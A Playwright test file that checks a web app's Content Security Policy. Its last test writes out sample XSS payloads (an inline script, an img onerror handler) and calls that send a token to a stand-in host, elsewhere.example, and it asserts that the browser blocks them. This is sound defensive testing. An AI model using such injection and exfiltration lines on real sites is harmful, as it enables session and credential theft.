import { expect, test, type Page } from '@playwright/test';

/**
 * AUD-07: the browser's own block list, on the built site as Pages serves it. Nothing here reaches another
 * site: their addresses are answered by the test.
 */
test.describe.configure({ mode: 'parallel' });

/** Collects what the browser refused, from before the first script runs. */
async function refusals(page: Page): Promise<() => Promise<string[]>> {
  await page.addInitScript(() => {
    const seen: string[] = [];
    Object.assign(window, { refused: seen });
    document.addEventListener('securitypolicyviolation', (event) => seen.push(`${event.effectiveDirective} ${event.blockedURI}`));
  });
  return () => page.evaluate(() => (window as unknown as { refused: string[] }).refused);
}

const enforced = (headers: Record<string, string>) => headers['content-security-policy'] ?? '';

test('every page comes with the policy, and the voice-note encoder with its own', async ({ request, page }) => {
  for (const path of ['/', '/today', '/privacy']) expect(enforced((await request.get(path)).headers()), path).toContain("default-src 'self'; script-src 'self' 'sha256-");
  const encoder = page.waitForResponse(/\/assets\/encoderWorker/);
  await page.goto('/dev/bitrate');
  await page.getByRole('button', { name: /exact 5-minute size/ }).click();
  expect(enforced((await encoder).headers())).toBe("default-src 'none'; script-src 'self' 'unsafe-eval' 'wasm-unsafe-eval'; connect-src 'self'");
  // Really encodes: WebAssembly runs inside the worker.
  await expect(page.getByTestId('signal')).toContainText('5 min test signal: ', { timeout: 40_000 });
});

test('the app’s screens need nothing the policy refuses', async ({ page }) => {
  test.slow();
  const refused = await refusals(page);
  await page.route(/verses\.quran\.foundation|api\.aladhan\.com/, (route) => route.fulfill({ status: 404, body: '' }));
  for (const path of ['/', '/about', '/rules', '/join/2027', '/privacy', '/sign-in', '/dev/today', '/dev/you/membership', '/dev/community',
    '/dev/quran', '/dev/quran-focus', '/dev/learn', '/dev/admin-payments', '/dev/weekly-story', '/dev/share-cards', '/dev/ayah-card', '/dev/components']) {
    await page.goto(path, { waitUntil: 'load' });
    await expect(page.locator('#root')).not.toBeEmpty();
    // Until the page's own files are in, so all of them are checked. Safari drops the rest when the page is left, and the app would reload.
    await page.waitForLoadState('networkidle');
    expect(await refused(), path).toEqual([]);
  }
});

test('Paystack and Turnstile can load, open their window and answer', async ({ page }) => {
  const refused = await refusals(page);
  // Paystack's own script does these three things (@paystack/inline-js 2.28.4); so does Turnstile's, with its frame.
  await page.route(/^https:\/\/([a-z]+\.)?(paystack\.co|paystack\.com|challenges\.cloudflare\.com)\//, (route) => {
    const url = route.request().url();
    return /\.js/.test(url)
      ? route.fulfill({ contentType: 'text/javascript', headers: { 'access-control-allow-origin': '*' }, body: `window.ran = [...(window.ran || []), '${new URL(url).host}'];` })
      : route.fulfill({ contentType: 'text/html', headers: { 'access-control-allow-origin': '*' }, body: 'ok' });
  });
  await page.route('https://challenges.cloudflare.com/**', (route) => route.fulfill(/api\.js/.test(route.request().url())
    ? { contentType: 'text/javascript', body: "window.ran = [...(window.ran || []), 'challenges.cloudflare.com'];" } : { contentType: 'text/html', body: 'ok' }));
  await page.goto('/privacy');
  const ran = await page.evaluate(async () => {
    const script = (src: string) => new Promise((done, fail) => { const s = Object.assign(document.createElement('script'), { src, onload: done, onerror: fail }); document.head.append(s); });
    await script('https://js.paystack.co/v2/inline.js');
    await script('https://challenges.cloudflare.com/turnstile/v0/api.js?render=explicit');
    for (const src of ['https://checkout.paystack.com/popup?precheckout=true', 'https://challenges.cloudflare.com/cdn-cgi/frame']) {
      await new Promise((done) => document.body.append(Object.assign(document.createElement('iframe'), { src, onload: done })));
    }
    const answers = await Promise.all(['https://api.paystack.co/transaction/verify_access_code/x', 'https://standard.paystack.co/x']
      .map((url) => fetch(url).then((r) => r.status)));
    const style = document.createElement('style');
    style.textContent = '#root { outline: 1px solid red }';
    document.head.append(style);
    return { ran: (window as unknown as { ran: string[] }).ran, answers, styled: getComputedStyle(document.getElementById('root')!).outlineWidth };
  });
  expect(ran).toEqual({ ran: ['js.paystack.co', 'challenges.cloudflare.com'], answers: [200, 200], styled: '1px' });
  expect(await refused()).toEqual([]);
});

test('a script that gets onto a page can’t run, and nothing can be sent elsewhere', async ({ page }) => {
  const refused = await refusals(page);
  let reached = 0;
  await page.route('https://elsewhere.example/**', (route) => { reached += 1; return route.fulfill({ contentType: 'text/javascript', headers: { 'access-control-allow-origin': '*' }, body: 'window.pwned = true' }); });
  await page.goto('/privacy');
  const sent = await page.evaluate(async () => {
    const inline = document.createElement('script');
    inline.textContent = 'window.pwned = true';
    document.head.append(inline);
    document.body.insertAdjacentHTML('beforeend', '<img src="x" onerror="window.pwned = true">');
    await new Promise((done) => document.head.append(Object.assign(document.createElement('script'), { src: 'https://elsewhere.example/a.js', onload: done, onerror: done })));
    document.body.append(Object.assign(document.createElement('iframe'), { src: 'https://elsewhere.example/frame' }));
    new Image().src = 'https://elsewhere.example/pixel?token=1';
    const answer = await fetch('https://elsewhere.example/collect', { method: 'POST', body: 'token' }).then(() => 'sent', () => 'refused');
    await new Promise((done) => setTimeout(done, 300));
    return { answer, pwned: (window as unknown as { pwned?: boolean }).pwned ?? false };
  });
  expect(sent).toEqual({ answer: 'refused', pwned: false });
  expect(reached).toBe(0);
  expect(new Set((await refused()).map((line) => line.split(' ')[0]))).toEqual(new Set(['script-src-elem', 'script-src-attr', 'frame-src', 'img-src', 'connect-src']));
});
